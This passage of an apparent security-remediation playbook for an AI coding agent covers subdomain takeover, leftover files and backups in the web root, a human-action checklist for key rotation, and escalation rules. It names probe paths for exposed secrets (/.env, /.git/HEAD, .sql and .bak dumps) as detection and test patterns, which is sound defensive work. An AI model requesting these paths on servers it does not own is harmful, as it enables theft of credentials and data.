- **If you can't fix it now**: edge deny rule plus IP allowlist immediately, and rotate anything exposed. `mitigated`, with a `due` date for disabling at the source.
- **Effort / risk of breakage**: S / S.

---

## DNS and published files

### 25. Dangling DNS record / subdomain takeover
- **In plain words**: a name under your domain still points to a hosting account, server address or mail service you no longer use. Someone else can take that account name and then speak under your name: fake login pages with a valid certificate, access to cookies, mail from your domain.
- **Ask first**: who manages the DNS zone, and can they export it? Which services were cancelled in the last years? No answer: handle the records visible in the repo and list the export as a human action.
- **Fix** (detection and Terraform sample: iac-cloud-containers.md §9):
  1. `[You: DNS admin]` Export the zone (all record types) and store it without secrets; `[Claude]` compares it with the resources in the repo and marks every record whose target is not in use or unknown.
  2. `[You: DNS admin]` For a record whose target no longer exists: **delete the record now**. If the name is still needed, first create the hosting again under your own account, then keep the record.
  3. `[Claude]` In IaC replace text targets by references to the resource; add a policy test that refuses text targets of hosting providers.
  4. `[Claude]` Remove wildcard trust: cookies without `Domain`, exact lists for CORS, CSP and OAuth redirect URIs.
  5. `[You: hosting admin]` Switch on domain verification where the provider has it; add to the shutdown routine: "delete DNS first, then the hosting".
- **Fixes that look right but aren't**: registering only the one name a report mentions; a redirect on the main site; lowering the TTL; removing the CNAME but leaving a wildcard record that points to the same provider; keeping the record "because we may need it again".
- **Roll out without breaking production**: before deleting, look at the requests for that name for a week if the target still answers, and search code, mails and partner documents for it. Note the old value; putting a record back takes minutes.
- **Was it exploited?**: open the name: does it show content that is not yours? Look in the public certificate transparency logs for certificates you did not order for that name; DMARC reports for mail from unknown senders. Foreign content: this is an incident. Delete the record, end sessions if cookies were set for the whole domain, inform whoever owns security.
- **Prove it**: `dig +short CNAME <NAME>` and `dig +short A <NAME>` return nothing or a target you own; the policy test fails for a text target and passes for a reference; the zone comparison has no line "unknown".
- **If you can't fix it now**: take the name back by creating the resource in your own account at the provider. `mitigated` with a `due` date.
- **Effort / risk of breakage**: S for one record, M for a whole zone / S.

### 26. Directory listing, backups and leftover files in the web root
- **In plain words**: the web server hands out files nobody meant to publish: a list of a folder, an old copy of the configuration, a database dump, the Git folder, a test page. Attackers ask for these names on every server.
- **Fix** (detection: web-frontend-and-middleware.md §17):
  1. `[Claude]` Publish only the build output folder; fix `COPY`, `root` or `express.static`; extend `.dockerignore` (`.git`, `.env*`, `*.bak`, `*.sql`, `*.map`).
  2. `[Claude]` Listing off in the server configuration; rules that answer 404 for dotfiles and backup endings, with an exception for `/.well-known/`.
  3. `[Claude]` Remove sample, installer and info pages; a build test that lists the published folder and fails on endings outside the allowlist.
  4. `[You: server or storage access]` Compare the **running** server and bucket with the repo: files copied there by hand are not in the code. Move backups to private storage, then delete them from the web root.
  5. `[You]` Everything in a file that was reachable counts as read: rotate passwords and keys (playbook 1); a customer database needs the breach assessment at the end of this file.
- **Fixes that look right but aren't**: an empty `index.html` in one folder; a `robots.txt` entry (it announces the path); renaming `backup.zip` to a longer name; blocking `.bak` but not `~`, `.old`, `.swp`; deleting the file but not the copy in the CDN cache.
- **Roll out without breaking production**: search the logs for legitimate use of listings (partners who fetch files) and give them an export with a login. Rules for dotfiles must let certificate renewal under `/.well-known/` pass. Purge the CDN afterwards.
- **Was it exploited?**: access log: answer 200 for names ending in `.bak`, `.sql`, `.zip`, `.env`, `.git/`, `phpinfo.php`, and large answers for folder addresses.
- **Prove it**: against the production image started locally: a folder without an index page, `/.env`, `/.git/HEAD`, `/index.html.bak` → 403 or 404; a normal page, a style sheet and `/.well-known/` work; the build test fails when you add `x.sql`.
- **If you can't fix it now**: delete the files and switch listing off today; the rest later. `mitigated`.
- **Effort / risk of breakage**: S / S.

---

## Human-action checklist template

Emit this for the developer whenever a playbook has `[You]` steps. One row per action, in the order they must happen. Put it in chat and in the report; mirror each row in the finding (`action_owner: "user"`). No secret values in any cell.

```markdown
### Actions only you can do: <FINDING_ID> <short title>
Do these in order. Tell me when each is done and paste the non-secret output of the "check" so I can record it.

| # | Action | Where | Exact steps | Who can do it | Check that it worked | Done? |
|---|---|---|---|---|---|---|
| 1 | Create a replacement key for `ci-deploy` | AWS console → IAM → Users → ci-deploy → Security credentials (or CLI) | `aws iam create-access-key --user-name ci-deploy`; store the result straight into the secret manager, not chat | AWS IAM admin | New key ID visible (first 4 / last 4 only) | [ ] |
| 2 | Update the CI secret | GitHub → repo → Settings → Secrets and variables → Actions | `gh secret set AWS_SECRET_ACCESS_KEY` (paste when prompted) | Repo admin | Next deploy run is green | [ ] |
| 3 | Deactivate the old key `AKIA…7XQZ` | AWS IAM | `aws iam update-access-key --user-name ci-deploy --access-key-id <OLD_ID> --status Inactive` | AWS IAM admin | `get-access-key-last-used` shows no use after step 2 | [ ] |
| 4 | Review usage of the old key since <first-commit date> | CloudTrail | `aws cloudtrail lookup-events --lookup-attributes AttributeKey=AccessKeyId,AttributeValue=<OLD_ID>` | AWS read access | No unknown IPs, regions or actions; tell me if there are | [ ] |

If any check shows something you don't recognize, stop and read "When to stop and get a human".
```

Rules for filling it in:
- Use the developer's real resource names from the repo (user, bucket, role, workflow), not generic ones. If a name is unknown, say what to look for.
- One action per row, written so that someone who has never opened that console can follow it. Give the console path and the CLI form when both exist.
- Say who is able to do it (repo admin, cloud admin, DBA, registry owner). If the developer is not that person, the row is a request they forward.
- When the developer reports back, update `history`, set `fix.verification` from the "Check" column, and only then move the finding to `fixed`.

## When to stop and get a human

Stop fixing, tell the developer plainly, and recommend they bring in whoever owns security or incident response (or an outside incident-response firm if there is nobody) when any of these is true:

- **Suspected active compromise**: usage of a leaked credential from unknown IPs or regions, resources nobody created (instances, users, keys, functions), logging turned off, a malicious package that ran, ransom notes, unexplained data egress or billing spikes. Preserve evidence: do not delete logs, instances or the affected commits; snapshot before rebuilding.
- **A live cloud-admin, root, organization-owner or CI-signing/publishing credential has leaked.** Revoking it is urgent and may break production; that trade-off belongs to a named human, immediately. Claude lists the exact revoke steps and the consumers; it does not wait for a tidy rollout.
- **The step needs production console or admin access, or changes production data or access.** Claude prepares the exact steps and the rollback; a person with the access performs them. Claude never asks for or handles the credentials.
- **Personal, health, payment or other regulated data may have been exposed** (public bucket, open database, leaked dump). Whether this is a notifiable breach, and to whom and by when, is a legal assessment for the organization's legal/privacy contact; deadlines can be short (for example 72 hours under GDPR). Claude records the facts (what, since when, what the logs show or cannot show) and does not make the call.
- **Rotating or closing something will cause an outage that someone must approve**, or the fix needs a design decision (new network layout, new IAM model, major upgrade).
- **You are asked to accept the risk instead.** Only a named human approver can; draft the justification and compensating controls and leave `approved_by` empty (findings-lifecycle.md).

In every one of these cases the finding stays `open` (or `fix_pending` if part of the fix is already written) with `action_owner: "user"`, the report says what was and was not done, and the checklist above tells the developer what to do next.
